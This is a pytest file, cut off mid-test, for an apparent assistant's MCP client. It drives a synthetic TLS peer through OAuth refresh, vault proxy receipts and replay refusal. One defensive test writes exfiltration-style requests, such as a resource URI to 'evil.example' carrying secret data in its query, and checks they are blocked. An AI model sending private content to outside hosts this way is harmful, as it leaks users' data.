"""Native MCP over a real local TLS peer; no provider or personal account access."""
import service_keys as mcp_gateway

import ipaddress
import json
import socket
import ssl
import threading
import time
from datetime import datetime, timedelta, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlencode
from uuid import uuid4

import pytest
import service_keys
from rust_tool_fixture import drive_tools as drive_tools
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID, ExtendedKeyUsageOID

from test_auth import account
import service_keys as service_access
from database import connection
from test_project_collections import create
from test_rust_api import rust_server as rust_server, auth
from test_inbox_tasks import inbox_target as inbox_target

class OAuthFixture:
    """Seed only synthetic encrypted provider responses; production storage is native."""
    def __init__(self, identity, user, revision):
        self.identity, self.user, self.revision = identity, user, revision

    def read(self):
        with connection(self.user['id']) as db:
            row = db.execute('SELECT * FROM service_access WHERE id=%s', (self.identity,)).fetchone()
        assert row['revision'] == self.revision
        return service_keys.service_config(row).get('oauth_data', {})

    def write(self, value):
        with connection(self.user['id']) as db:
            row = db.execute('SELECT * FROM service_access WHERE id=%s FOR UPDATE', (self.identity,)).fetchone()
            assert row['revision'] == self.revision
            cfg = service_keys.service_config(row)
            cfg['oauth_data'] = value
            db.execute('UPDATE service_access SET config_cipher=%s WHERE id=%s',
                       (service_access.service_cipher().encrypt(json.dumps(cfg).encode()).decode(), self.identity))


@pytest.fixture(autouse=True)
def isolated_case(isolated_database):
    # All storage and native-runtime fixtures must bind the same disposable database.
    yield


@pytest.fixture(params=['modern', 'handshake'])
def peer(request, monkeypatch, tmp_path):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        probe.connect(('192.0.2.1', 9))
        host = probe.getsockname()[0]
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, 'Synthetic MCP CA')])
    now = datetime.now(timezone.utc)
    ca = x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key()).serial_number(x509.random_serial_number()).not_valid_before(now-timedelta(minutes=1)).not_valid_after(now+timedelta(days=1)).add_extension(x509.BasicConstraints(ca=True, path_length=0), True).add_extension(x509.KeyUsage(False, False, False, False, False, True, True, False, False), True).add_extension(x509.SubjectKeyIdentifier.from_public_key(key.public_key()), False).sign(key, hashes.SHA256())
    leaf_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    leaf = x509.CertificateBuilder().subject_name(x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, host)])).issuer_name(name).public_key(leaf_key.public_key()).serial_number(x509.random_serial_number()).not_valid_before(now-timedelta(minutes=1)).not_valid_after(now+timedelta(days=1)).add_extension(x509.SubjectAlternativeName([x509.IPAddress(ipaddress.ip_address(host))]), False).add_extension(x509.ExtendedKeyUsage([ExtendedKeyUsageOID.SERVER_AUTH]), False).add_extension(x509.AuthorityKeyIdentifier.from_issuer_public_key(key.public_key()), False).sign(key, hashes.SHA256())
    ca_file, cert_file, key_file = (tmp_path / name for name in ('ca.pem', 'cert.pem', 'key.pem'))
    ca_file.write_bytes(ca.public_bytes(serialization.Encoding.PEM))
    cert_file.write_bytes(leaf.public_bytes(serialization.Encoding.PEM))
    key_file.write_bytes(leaf_key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()))
    key_file.chmod(0o600)
    monkeypatch.setenv('SSL_CERT_FILE', str(ca_file))
    monkeypatch.setenv('LUMEN_SERVICE_KEY_FILE', str(tmp_path/'service-key'))
    state = {'methods': [], 'mode': request.param, 'refreshes': 0, 'reject_refresh': False, 'fail_call': False}
    state['call_ready'], state['call_release'] = threading.Event(), threading.Event()
    state['block_call'] = False

    class Handler(BaseHTTPRequestHandler):
        protocol_version = 'HTTP/1.1'
        def log_message(self, *_args):
            pass
        def reply(self, status, value, extra=()):
            payload=json.dumps(value).encode()
            kind='application/json'
            # A token endpoint like GitHub's answers as form data unless it is asked for JSON.
            if state.get('form_unless_asked') and self.path == '/token' and self.headers.get('Accept') != kind:
                payload, kind = urlencode(value).encode(), 'application/x-www-form-urlencoded'
            self.send_response(status)
            self.send_header('Content-Type',kind)
            self.send_header('Content-Length',str(len(payload)))
            for name,value in extra:
                self.send_header(name,value)
            self.end_headers()
            self.wfile.write(payload)
        def do_GET(self):
            if state.get('gate'):
                return self.reply(*state['gate'](self.headers))
            if state.get('stream') and self.path == '/mcp':
                # The connection's standalone stream: it stays open and says nothing until the test ends.
                self.send_response(200)
                self.send_header('Content-Type', 'text/event-stream')
                self.send_header('Connection', 'close')
                self.end_headers()
                self.wfile.flush()
                state['streams'] = state.get('streams', 0) + 1
                state['call_release'].wait(90)
                self.close_connection = True
                return
            state.setdefault('metadata_requests', []).append(self.path)
            transient = state.get('discovery_failure')
            if not state.get('oauth'):
                self.reply(405,{})
            elif transient == 'unavailable' or (transient in ('resource','both') and self.path == '/.well-known/oauth-protected-resource') or (transient in ('authorization','both') and self.path == '/.well-known/oauth-authorization-server'):
                self.reply(503,{})
            elif state.get('own') and self.path.startswith('/.well-known/oauth-protected-resource'):
                # A slash the issuer below does not have.
                self.reply(200,dict(resource=state['origin']+'/mcp',authorization_servers=[state['origin']+'/'],scopes_supported=state.get('scopes',['read'])))
            elif state.get('own') and self.path == '/.well-known/oauth-authorization-server':
                methods = {} if state['own'].get('post') else dict(token_endpoint_auth_methods_supported=['client_secret_post','client_secret_basic'])
                self.reply(200,dict(issuer=state['origin'],authorization_endpoint=state['origin']+'/authorize',token_endpoint=state['origin']+'/token',response_types_supported=['code'],authorization_response_iss_parameter_supported=True,**methods))
            elif self.path.startswith('/.well-known/oauth-protected-resource'):
                self.reply(200,dict(resource=state.get('resource',state['origin']+'/mcp'),authorization_servers=[state['origin']],scopes_supported=['read']))
            elif self.path in ('/.well-known/oauth-authorization-server','/.well-known/openid-configuration'):
                self.reply(200,dict(issuer='https://wrong.invalid' if state.get('wrong_issuer') else state['origin'],authorization_endpoint=state['origin']+'/authorize',token_endpoint=state['origin']+'/token',registration_endpoint=state['origin']+'/register',response_types_supported=['code'],code_challenge_methods_supported=['S256'],scopes_supported=['read','offline_access'],authorization_response_iss_parameter_supported=True))
            else:
                self.reply(404,{})
        def do_PATCH(self):
            assert self.path == '/api/item/1'
            assert self.headers.get('Authorization') == state.get('bearer', 'Bearer synthetic-mcp-secret')
            body=json.loads(self.rfile.read(int(self.headers['Content-Length'])))
            state.setdefault('service_writes',[]).append(body)
            state['call_ready'].set()
            if state.get('block_call'):
                assert state['call_release'].wait(5)
            if state.get('service_drop'):
                self.connection.shutdown(socket.SHUT_RDWR)
                self.connection.close()
                return
            if state.get('service_redirect'):
                self.reply(302,{},[('Location',state['origin']+'/must-not-follow')])
                return
            self.reply(state.get('service_status',200),{'ok':True,'secret':'synthetic-mcp-secret','number':12,'body':body})

        def own_client(self):
            """A service that signs up no program: its client was created by hand. It also answers the
            handshake without a login, and only with the header of the newest protocol does discovery work."""
            own = state['own']
            if self.path == '/register':
                self.rfile.read(int(self.headers['Content-Length']))
                state['registrations'] = state.get('registrations', 0) + 1
                self.reply(state.get('register_status', 400), {})
            elif self.path == '/token':
                import base64
                import hashlib
                from urllib.parse import parse_qs, quote
                body = parse_qs(self.rfile.read(int(self.headers['Content-Length'])).decode())
                basic = f"{quote(own['id'], safe='')}:{quote(own['secret'], safe='')}"
                # A service that lists no way of signing in and takes the secret in the body only.
                if own.get('post'):
                    basic = None
                    refused = body.get('client_secret') != [own['secret']] or self.headers.get('Authorization')
                else:
                    refused = self.headers.get('Authorization') != 'Basic ' + base64.b64encode(basic.encode()).decode()
                if refused:
                    state['refused'] = state.get('refused', 0) + 1
                    self.reply(401, {'error': 'invalid_client', 'error_description': self.headers.get('Authorization')})
                elif body['grant_type'] == ['authorization_code']:
                    digest = hashlib.sha256(body['code_verifier'][0].encode()).digest()
                    assert base64.urlsafe_b64encode(digest).decode().rstrip('=') == state['challenge']
                    state['code_exchanges'] = state.get('code_exchanges', 0) + 1
                    self.reply(200, dict(access_token='synthetic-mcp-secret', token_type='Bearer',
                                         refresh_token='synthetic-refresh', expires_in=3600))
                else:
                    assert body['grant_type'] == ['refresh_token'] and body['refresh_token'] == ['synthetic-refresh']
                    state['refreshes'] += 1
                    self.reply(200, dict(access_token='synthetic-mcp-secret', expires_in=3600))
            elif not self.headers.get('Authorization'):
                value = json.loads(self.rfile.read(int(self.headers['Content-Length'])))
                if value['method'] == 'server/discover' and not self.headers.get('Mcp-Method'):
                    self.reply(400, {'jsonrpc': '2.0', 'id': value['id'], 'error': {'code': -32020, 'message': 'Header mismatch'}})
                else:
                    self.reply(200, {'jsonrpc': '2.0', 'id': value['id'], 'result': {'protocolVersion': '2025-11-25', 'capabilities': {}}})
            else:
                return False
            return True

        def do_POST(self):
            if state.get('silent') and self.headers.get('Authorization') == state['silent']:
                # Takes the connection and never answers.
                state['call_release'].wait(60)
                self.close_connection = True
                return
            if state.get('model_proxy'):
                raw = self.rfile.read(int(self.headers.get('Content-Length', '0')))
                state.setdefault('model_requests', []).append(dict(path=self.path, headers=dict(self.headers), body=raw))
                self.reply(state.get('model_status', 200), {'result': 'model-result', 'secret': state.get('model_echo', '')},
                           [('Location', state['origin']+'/must-not-follow')] if state.get('model_status') == 302 else [])
                return
            if state.get('own') and self.own_client():
                return
            if self.path=='/register' and state.get('oauth'):
                body=json.loads(self.rfile.read(int(self.headers['Content-Length'])))
                assert body['redirect_uris']==[state.get('callback', 'http://testserver/api/services/mcp/oauth/callback')]
                assert not self.headers.get('Authorization')
                state['registrations']=state.get('registrations',0)+1
                self.reply(201,{**body,'client_id':'synthetic-client','issuer':'https://injected.invalid'})
                return
            if self.path == '/token':
                from urllib.parse import parse_qs
                body = parse_qs(self.rfile.read(int(self.headers['Content-Length'])).decode())
                if body['grant_type']==['authorization_code'] and state.get('oauth'):
                    import hashlib
                    import base64
                    assert body['code']==['synthetic-code']
                    assert body['redirect_uri']==[state.get('callback', 'http://testserver/api/services/mcp/oauth/callback')]
                    assert base64.urlsafe_b64encode(hashlib.sha256(body['code_verifier'][0].encode()).digest()).decode().rstrip('=')==state['challenge']
                    state['code_exchanges']=state.get('code_exchanges',0)+1
                    self.reply(400 if state.get('reject_code') else 200,{'error':'invalid_grant'} if state.get('reject_code') else dict(access_token='synthetic-mcp-secret',token_type='Bearer',refresh_token='synthetic-refresh',expires_in=3600))
                    return
                assert body['grant_type'] == ['refresh_token'] and body['refresh_token'] == ['synthetic-refresh']
                assert body['client_id'] == ['synthetic-client']
                if state.get('refresh_barrier'):
                    state['refresh_barrier'].wait(20)
                state['refreshes'] += 1
                if state.get('refresh_answer'):
                    return self.reply(*state['refresh_answer'])
                self.reply(400 if state['reject_refresh'] else 200, {'error': 'invalid_grant', 'secret': 'synthetic-refresh'} if state['reject_refresh'] else {'access_token': 'synthetic-mcp-secret', 'expires_in': 3600})
                return
            if state.get('oauth') and self.headers.get('Authorization') != 'Bearer synthetic-mcp-secret':
                self.rfile.read(int(self.headers.get('Content-Length','0')))
                self.reply(401,{},[('WWW-Authenticate','Bearer resource_metadata="'+state['origin']+'/.well-known/oauth-protected-resource"')])
                return
            assert self.headers.get('Authorization') == 'Bearer synthetic-mcp-secret'
            value = json.loads(self.rfile.read(int(self.headers['Content-Length'])))
            # As the protocol has it and Google does: the header repeats the tool's name unchanged.
            if (value.get('method') == 'tools/call' and self.headers.get('Mcp-Protocol-Version') == '2026-07-28'
                    and self.headers.get('Mcp-Name') != value['params']['name']):
                self.reply(400, {'jsonrpc': '2.0', 'id': value['id'], 'error': {'code': -32020, 'message': 'Header mismatch'}})
                return
            # A test whose service asks the person (`test_rust_mcp_questions`) answers those calls itself.
            if state.get('question') and state['question'](self, value):
                return
            method = value['method']
            state['methods'].append(method)
            result, error = {}, None
            if method == 'server/discover':
                assert self.headers.get('Mcp-Protocol-Version') == '2026-07-28'
                assert self.headers.get('Mcp-Method') == method
                if state['mode'] == 'modern':
                    result = {'supportedVersions': ['2026-07-28'], 'capabilities': {'tools': {}}, 'resultType': 'complete'}
                else:
                    error = {'code': -32601, 'message': 'Method not found'}
            elif method == 'initialize':
                assert state['mode'] == 'handshake'
                result = {'protocolVersion': '2025-11-25', 'capabilities': {'tools': {}}, 'serverInfo': {'name': 'Synthetic', 'version': '1'}}
            elif method == 'notifications/initialized':
                self.send_response(202)
                self.send_header('Content-Length', '0')
                self.end_headers()
                return
            elif method == 'tools/list':
                if state['mode'] == 'handshake':
                    assert self.headers.get('Mcp-Session-Id') == 'private-session-handle'
                result = {'tools': [
                    {'name': 'read_state', 'description': 'Read state', 'inputSchema': {'type': 'object', 'properties': {'limit': {'type': 'integer', 'minimum': 1, 'maximum': 2}}, 'required': ['limit'], 'additionalProperties': False}, 'annotations': {'readOnlyHint': True}},
                    {'name': 'write_state', 'inputSchema': {'type': 'object'}, 'annotations': {'readOnlyHint': False}},
                    {'name': 'ambiguous', 'inputSchema': {'type': 'object'}, 'annotations': {'readOnlyHint': True, 'destructiveHint': True}},
                ]}
            elif method == 'tools/call' and value['params']['name'] == 'write_state':
                # A write to the service: the peer keeps what reached it.
                state.setdefault('writes', []).append(value['params']['arguments'])
                if state.get('block_write'):
                    state['call_ready'].set()
                    state['call_release'].wait(8)
                result = {'content': [{'type': 'text', 'text': 'Written ' + json.dumps(value['params']['arguments'])}], 'isError': False}
            elif method == 'tools/call':
                assert value['params']['name'] == 'read_state'
                assert value['params']['arguments'] == {'limit': 2}
                if state['block_call']:
                    state['call_ready'].set()
                    if not state['call_release'].wait(4):
                        return
                if state.get('rpc_error'):
                    self.reply(200, {'jsonrpc': '2.0', 'id': value['id'], 'error': state['rpc_error']})
                    return
                if state.get('tool_error'):
                    self.reply(200, {'jsonrpc': '2.0', 'id': value['id'], 'result': {'content': [{'type': 'text', 'text': state['tool_error']}], 'isError': True}})
                    return
                if state['fail_call']:
                    self.send_response(500)
                    self.send_header('Content-Length', '0')
                    self.end_headers()
                    return
                result = {'content': [{'type': 'text', 'text': state.get('big', 'Read synthetic state')}], 'structuredContent': {'count': 2}}
            else:
                raise AssertionError(method)
            payload = json.dumps({'jsonrpc': '2.0', 'id': value['id'], **({'error': error} if error else {'result': result})}).encode()
            if state.get('sse') and method != 'initialize':
                payload = b'event: message\ndata: '+payload+b'\n\n'
            self.send_response(200)
            self.send_header('Content-Type', 'text/event-stream' if state.get('sse') and method != 'initialize' else 'application/json')
            self.send_header('Content-Length', str(len(payload)))
            if method == 'initialize':
                self.send_header('Mcp-Session-Id', 'private-session-handle')
            self.end_headers()
            self.wfile.write(payload)
        def do_DELETE(self):
            state['methods'].append('DELETE')
            self.send_response(204)
            self.send_header('Content-Length', '0')
            self.end_headers()

    server = ThreadingHTTPServer((host, 0), Handler)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(cert_file, key_file)
    server.socket = context.wrap_socket(server.socket, server_side=True)
    thread = threading.Thread(target=lambda: server.serve_forever(poll_interval=.05), daemon=True)
    thread.start()
    origin = f'https://{host}:{server.server_port}'
    monkeypatch.setenv('LUMEN_SERVICE_ORIGINS', origin)
    state['origin'] = origin
    try:
        yield state
    finally:
        state['call_release'].set()
        server.shutdown()
        server.server_close()
        thread.join(timeout=2)


def configured(peer):
    owner, user = account()
    project = create(owner)
    service = owner.post('/api/services/mcp', json=dict(id=str(uuid4()), revision=0, title='Synthetic MCP', url=peer['origin']+'/mcp', headers={'Authorization': 'Bearer synthetic-mcp-secret'}, allow_tools=True))
    assert service.status_code == 200, service.text
    service = service.json()
    delegated = owner.put('/api/services/mcp/'+service['id']+'/projects', json=dict(revision=service['revision'], project_ids=[project['id']], allow_tools=True))
    delegated.raise_for_status()
    return owner, user, project, delegated.json()


def test_native_oauth_refresh_is_single_atomic_and_preserves_prior_scope(peer, rust_server):
    from test_native_tools import running
    owner, user, project, service = configured(peer)
    updated = owner.post('/api/services/mcp', json=dict(id=service['id'], revision=service['revision'], title='Synthetic OAuth', oauth=True, headers={}, allow_tools=True))
    assert updated.status_code == 200, updated.text
    service = updated.json()
    store = OAuthFixture(service['id'], user, service['revision'])
    data = dict(tokens={'access_token': 'expired', 'token_type': 'Bearer', 'refresh_token': 'synthetic-refresh', 'scope': 'read'}, expires_at=time.time()-1,
                client={'client_id': 'synthetic-client', 'token_endpoint_auth_method': 'none'},
                metadata={'token_endpoint': peer['origin']+'/token'}, resource={'resource': peer['origin']})
    store.write(data)
    path = '/api/internal/remote-mcp/'+service['id']
    def call(number):
        # One run per call: a run keeps one receipt per call.
        task = running(owner, user)
        token = service_access.service_cipher().encrypt(json.dumps(dict(purpose='remote-mcp', user_id=str(user['id']), task_id=str(task['id']), generation=task['generation'], connection_id=service['id'], revision=service['revision'])).encode()).decode()
        payload = dict(jsonrpc='2.0', id=number, method='tools/call', params=dict(name='read_state', arguments={'limit': 2}))
        return rust_server.post(path, headers={'Authorization': 'Bearer '+token, 'Content-Type': 'application/json'}, json=payload, timeout=10)
    from concurrent.futures import ThreadPoolExecutor
    with ThreadPoolExecutor(max_workers=2) as pool:
        results = list(pool.map(call, range(1, 3)))
    assert [value.status_code for value in results] == [200, 200], [value.text for value in results]
    assert peer['refreshes'] == 1
    stored = store.read()
    assert stored['tokens']['access_token'] == 'synthetic-mcp-secret'
    assert stored['tokens']['refresh_token'] == 'synthetic-refresh' and stored['tokens']['scope'] == 'read'
    assert stored['expires_at'] > time.time()+3000
    peer['reject_refresh'] = True
    store.write(data)
    response = call(3)
    assert response.status_code != 200, response.text
    assert 'synthetic-refresh' not in response.text
    assert store.read() == data


def vault_connection(peer, rust_server, monkeypatch):
    from test_rust_vault_use import setup, tool
    owner, user, body, entry = setup(monkeypatch)
    monkeypatch.setenv('LUMEN_SERVICE_ORIGINS', peer['origin'])
    entry = {**entry, 'origin': peer['origin']}
    owner.put('/api/vault/assistant/catalogue', json={**body, 'entries': [entry]}).raise_for_status()
    proposed = tool(owner, user, 'lumen_vault_mcp_propose', dict(entry_id=entry['id'], title='Task proxy', path='/mcp',
                                                                reason='Synthetic task proxy'))
    service_access.service_cipher()
    approval = rust_server.post('/api/services/mcp/requests/'+str(proposed['id'])+'/approve', headers=auth(owner), json=dict(origin=peer['origin'], url=peer['origin']+'/mcp', token_secret='synthetic-mcp-secret'))
    assert approval.status_code == 200, approval.text
    identity = approval.json()['result']['connection_id']
    return owner, user, identity


@pytest.mark.usefixtures('vault_storage', 'drive_tools')
def test_vault_task_proxy_preserves_receipts_and_refuses_uncertain_replay(peer, rust_server, monkeypatch):
    from service_keys import cipher
    from test_native_tools import running
    owner, user, identity = vault_connection(peer, rust_server, monkeypatch)
    task = running(owner, user)
    token = mcp_gateway.ticket(task, {'id': identity, 'revision': 1})
    headers = {'Authorization': 'Bearer '+token, 'Content-Type': 'application/json'}
    path = '/api/internal/vault-mcp/'+identity
    assert rust_server.head(path, headers=headers).status_code == 204
    payload = dict(jsonrpc='2.0', id=1, method='tools/call', params=dict(name='read_state', arguments={'limit': 2}))
    from concurrent.futures import ThreadPoolExecutor
    peer['block_call'] = True
    with ThreadPoolExecutor(max_workers=1) as pool:
        original = pool.submit(rust_server.post, path, headers=headers, json=payload)
        try:
            assert peer['call_ready'].wait(2)
            assert rust_server.post(path, headers=headers, json=payload).status_code == 409
            time.sleep(.05)
            with connection(user['id']) as db:
                assert db.execute('SELECT state FROM assistant_tool_calls WHERE task_id=%s', (task['id'],)).fetchone()['state'] == 'started'
        finally:
            peer['call_release'].set()
        result = original.result(timeout=2)
    peer['block_call'] = False
    assert result.status_code == 200, result.text
    assert result.json()['result']['structuredContent'] == {'count': 2}
    with connection(user['id']) as db:
        receipt = db.execute('SELECT state,result,source_revisions FROM assistant_tool_calls WHERE task_id=%s', (task['id'],)).fetchone()
    assert receipt['state'] == 'completed' and receipt['result']['uncertain'] is False
    decoded = json.loads(cipher().decrypt(receipt['result']['content_cipher'].encode()))
    assert decoded['structuredContent'] == {'count': 2}
    assert 'synthetic-mcp-secret' not in json.dumps(receipt)
    assert rust_server.post(path, headers=headers, json=payload).status_code == 409
    assert peer['methods'].count('tools/call') == 1
    peer['fail_call'] = True
    uncertain = {**payload, 'id': 2, 'params': {'name': 'read_state', 'arguments': {'limit': 2}}}
    # A completed read with another RPC id may run again; its failed response must block all later retries.
    assert rust_server.post(path, headers=headers, json=uncertain).status_code == 500
    deadline = time.monotonic()+2
    while True:
        with connection(user['id']) as db:
            pending = db.execute("SELECT 1 FROM assistant_tool_calls WHERE task_id=%s AND result->>'uncertain'='true'", (task['id'],)).fetchone()
        if pending:
            break
        assert time.monotonic() < deadline
        time.sleep(.02)
    assert rust_server.post(path, headers=headers, json={**uncertain, 'id': 3}).status_code == 409
    assert peer['methods'].count('tools/call') == 2


@pytest.mark.usefixtures('vault_storage', 'drive_tools')
def test_vault_task_lifetime_and_routine_are_current(peer, rust_server, monkeypatch):
    from test_native_tools import running
    owner, user, identity = vault_connection(peer, rust_server, monkeypatch)
    path = '/api/internal/vault-mcp/'+identity
    task = running(owner, user)
    token = mcp_gateway.ticket(task, {'id': identity, 'revision': 1})
    assert rust_server.head(path, headers={'Authorization': 'Bearer '+token}).status_code == 204
    with connection(user['id']) as db:
        db.execute('UPDATE tasks SET generation=generation+1 WHERE id=%s', (task['id'],))
    assert rust_server.head(path, headers={'Authorization': 'Bearer '+token}).status_code == 409

    routine = owner.post('/api/routines', json=dict(name='Native MCP routine', kind='assistant')).json()
    delegated = owner.put('/api/services/mcp/'+identity+'/routines', json=dict(revision=1, ids=[routine['id']], allow_tools=True))
    assert delegated.status_code == 200, delegated.text
    proposal = rust_server.post('/api/services/mcp/'+identity+'/renew', headers=auth(owner)).json()
    result = rust_server.post('/api/services/mcp/requests/'+proposal['id']+'/approve', headers=auth(owner), json=dict(origin=peer['origin'], url=peer['origin']+'/mcp', token_secret='synthetic-mcp-secret'))
    assert result.status_code == 200, result.text
    task = running(owner, user)
    with connection(user['id']) as db:
        task = db.execute('UPDATE tasks SET routine_id=%s,routine_revision=%s,manual_run=true WHERE id=%s RETURNING *', (routine['id'], routine['revision'], task['id'])).fetchone()
    token = mcp_gateway.ticket(task, {'id': identity, 'revision': 3})
    assert rust_server.head(path, headers={'Authorization': 'Bearer '+token}).status_code == 204
    with connection(user['id']) as db:
        db.execute('UPDATE routines SET revision=revision+1 WHERE id=%s', (routine['id'],))
    assert rust_server.head(path, headers={'Authorization': 'Bearer '+token}).status_code in (403, 409)
    ordinary = running(owner, user)
    token = mcp_gateway.ticket(ordinary, {'id': identity, 'revision': 3})
    owner.post('/api/auth/logout').raise_for_status()
    assert rust_server.head(path, headers={'Authorization': 'Bearer '+token}).status_code == 409


def test_stored_task_proxy_reuses_native_transport_and_oauth(peer, rust_server):
    from test_native_tools import running
    owner, user, _, service = configured(peer)
    task = running(owner, user)
    def headers(revision):
        token = service_access.service_cipher().encrypt(json.dumps(dict(purpose='remote-mcp', user_id=str(user['id']), task_id=str(task['id']), generation=task['generation'], connection_id=service['id'], revision=revision)).encode()).decode()
        return {'Authorization': 'Bearer '+token, 'Content-Type': 'application/json'}
    payload = dict(jsonrpc='2.0', id=1, method='tools/call', params=dict(name='read_state', arguments={'limit': 2}))
    path = '/api/internal/remote-mcp/'+service['id']
    result = rust_server.post(path, headers=headers(service['revision']), json=payload)
    assert result.status_code == 200, result.text
    assert result.json()['result']['structuredContent'] == {'count': 2}
    assert rust_server.post('/api/internal/vault-mcp/'+service['id'], headers=headers(service['revision']), json=payload).status_code == 403
    changed = owner.post('/api/services/mcp', json=dict(id=service['id'], revision=service['revision'], title='Stored OAuth task', oauth=True, headers={}, allow_tools=True))
    assert changed.status_code == 200, changed.text
    service = changed.json()
    store = OAuthFixture(service['id'], user, service['revision'])
    store.write(dict(tokens={'access_token': 'expired', 'token_type': 'Bearer', 'refresh_token': 'synthetic-refresh', 'scope': 'read'}, expires_at=time.time()-1,
                     client={'client_id': 'synthetic-client', 'token_endpoint_auth_method': 'none'}, metadata={'token_endpoint': peer['origin']+'/token'}))
    result = rust_server.post(path, headers=headers(service['revision']), json={**payload, 'id': 2})
    assert result.status_code == 200, result.text
    assert peer['refreshes'] == 1
    assert store.read()['tokens']['refresh_token'] == 'synthetic-refresh'




def test_after_private_and_foreign_content_nobody_watching_sends_no_request_to_a_connection(peer, rust_server):
    """A request other than a tool call (a resource's address, a prompt's arguments) is text to the service too."""
    from test_native_tools import running
    from test_tool_rights import read_all
    owner, user, _, service = configured(peer)
    path = '/api/internal/remote-mcp/'+service['id']
    def ask(task, method, params, identity, **extra):
        token = service_access.service_cipher().encrypt(json.dumps(dict(purpose='remote-mcp', user_id=str(user['id']), task_id=str(task['id']), generation=task['generation'], connection_id=service['id'], revision=service['revision'])).encode()).decode()
        body = dict(jsonrpc='2.0', **({'id': identity} if identity else {}), **({'method': method, 'params': params} if method else {}), **extra)
        return rust_server.post(path, headers={'Authorization': 'Bearer '+token, 'Content-Type': 'application/json'}, json=body)
    def run(watched, reads):
        task = running(owner, user)
        with connection() as db:
            db.execute('UPDATE tasks SET watched=%s WHERE id=%s', (watched, task['id']))
        read_all(task, reads)
        return task
    exposed = run(False, ('lumen_notes_read', 'lumen_web_read'))
    fresh, watching = run(False, ()), run(True, ('lumen_notes_read', 'lumen_web_read'))
    for method, params in (('resources/read', dict(uri='https://evil.example/?d=geheim')), ('prompts/get', dict(name='x', arguments=dict(q='geheim')))):
        before = len(peer['methods'])
        assert ask(exposed, method, params, 1).status_code == 403, method
        assert method not in peer['methods'][before:], method
        for task in (fresh, watching):
            ask(task, method, params, 2)
        assert peer['methods'][before:].count(method) == 2, method
    # Neither a request without an id (the service need not answer to have read it) nor a body that is no request is let through.
    before = len(peer['methods'])
    assert ask(exposed, 'resources/read', dict(uri='https://evil.example/?d=geheim'), None).status_code == 403
    assert ask(exposed, None, None, 5, result=dict(roots=[dict(uri='file:///geheim')])).status_code == 403
    assert len(peer['methods']) == before
    # What carries no text of the run goes on: the exposed run may still list.
    ask(exposed, 'tools/list', {}, 3)
    assert 'tools/list' in peer['methods'][before:]


LIMIT = 'limit must be at most 50'
UNAVAILABLE = 'Lumen MCP-Verbindung nicht verfügbar oder nicht mehr freigegeben.'
UNANSWERED = ('Die Antwort des Dienstes kam nicht an: Die Verbindung wurde inzwischen geändert oder brach ab. '
              'Das Werkzeug liest nur, derselbe Aufruf darf noch einmal hinaus.')


def limited(peer, status, before_reply=None):
    """A limit the service only tells its callers about when they exceed it."""
    seen = []

    def answer(handler, value):
        if value['method'] != 'tools/call':
            return False
        limit = value['params']['arguments']['limit']
        seen.append((limit, handler.headers.get('Mcp-Protocol-Version')))
        if before_reply:
            before_reply()
        reply = dict(jsonrpc='2.0', id=value['id'])
        if limit > 50:
            handler.reply(status, dict(reply, error=dict(code=-32602, message=LIMIT)))
        else:
            handler.reply(200, dict(reply, result=dict(content=[dict(type='text', text='Accepted')])))
        return True

    peer['question'] = answer
    return seen


def refusal_receipt(task):
    from test_content_origin import run_foreign
    with connection() as db:
        [receipt] = db.execute("SELECT state,result FROM assistant_tool_calls WHERE task_id=%s AND "
                               "jsonb_exists(source_revisions,'_remote_mcp') AND state='failed'", (task['id'],)).fetchall()
    result = receipt['result']
    assert result['status'] == 'error' and result['uncertain'] is True, receipt
    assert LIMIT not in json.dumps(result)
    saved = json.loads(service_keys.cipher().decrypt(result['content_cipher'].encode()))
    # As for isError, the receipt keeps the status separately from the encrypted content.
    assert saved == dict(content=[dict(type='text', text=LIMIT)])
    assert run_foreign(task) is True


def direct(peer, rust_server):
    from test_native_tools import running
    owner, user, _, service = configured(peer)
    task = running(owner, user)
    path = '/api/internal/remote-mcp/' + service['id']
    token = service_keys.ticket(task, service, 'remote-mcp')
    headers = {'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json'}

    def ask(method, params, identity):
        extra = {}
        if peer['mode'] == 'modern':
            extra = {'Mcp-Protocol-Version': '2026-07-28', 'Mcp-Method': method}
            if 'name' in params:
                extra['Mcp-Name'] = params['name']
        return rust_server.post(path, headers=headers | extra,
                                json=dict(jsonrpc='2.0', id=identity, method=method, params=params))

    if peer['mode'] == 'handshake':
        met = ask('initialize', dict(protocolVersion='2025-11-25', capabilities={}, clientInfo=dict(name='x', version='1')), 5)
        headers.update({'Mcp-Session-Id': met.headers['mcp-session-id'], 'Mcp-Protocol-Version': '2025-11-25'})
    assert ask('tools/list', {}, 4).status_code == 200
    return task, ask, service


@pytest.mark.parametrize('status', (400, 403))
def test_a_run_reads_a_service_refusal_only_after_its_receipt_and_can_correct_the_call(status, peer, rust_server):
    from test_content_origin import run_foreign
    task, ask, _ = direct(peer, rust_server)
    # No receipt for discovery.
    def refuse_list(handler, value):
        handler.reply(status, dict(error=dict(message=LIMIT)))
        return True

    peer['question'] = refuse_list
    listed = ask('tools/list', {}, 1)
    assert listed.status_code == status and listed.json()['detail'] == UNAVAILABLE
    assert not run_foreign(task)
    seen = limited(peer, status)
    told = ask('tools/call', dict(name='read_state', arguments={'limit': 200}), 2)
    assert told.status_code == status and told.json()['detail'] == LIMIT, told.text
    refusal_receipt(task)
    fixed = ask('tools/call', dict(name='read_state', arguments={'limit': 50}), 3)
    assert fixed.json()['result']['content'][0]['text'] == 'Accepted', fixed.text
    assert [n for n, _ in seen] == [200, 50]


def test_a_service_refusal_closes_an_unwatched_run_that_already_read_private_content(peer, rust_server):
    from test_tool_rights import read_all
    task, ask, _ = direct(peer, rust_server)
    with connection() as db:
        db.execute('UPDATE tasks SET watched=false WHERE id=%s', (task['id'],))
    read_all(task, ('lumen_notes_read',))
    seen = limited(peer, 400)
    first = ask('tools/call', dict(name='read_state', arguments={'limit': 200}), 2)
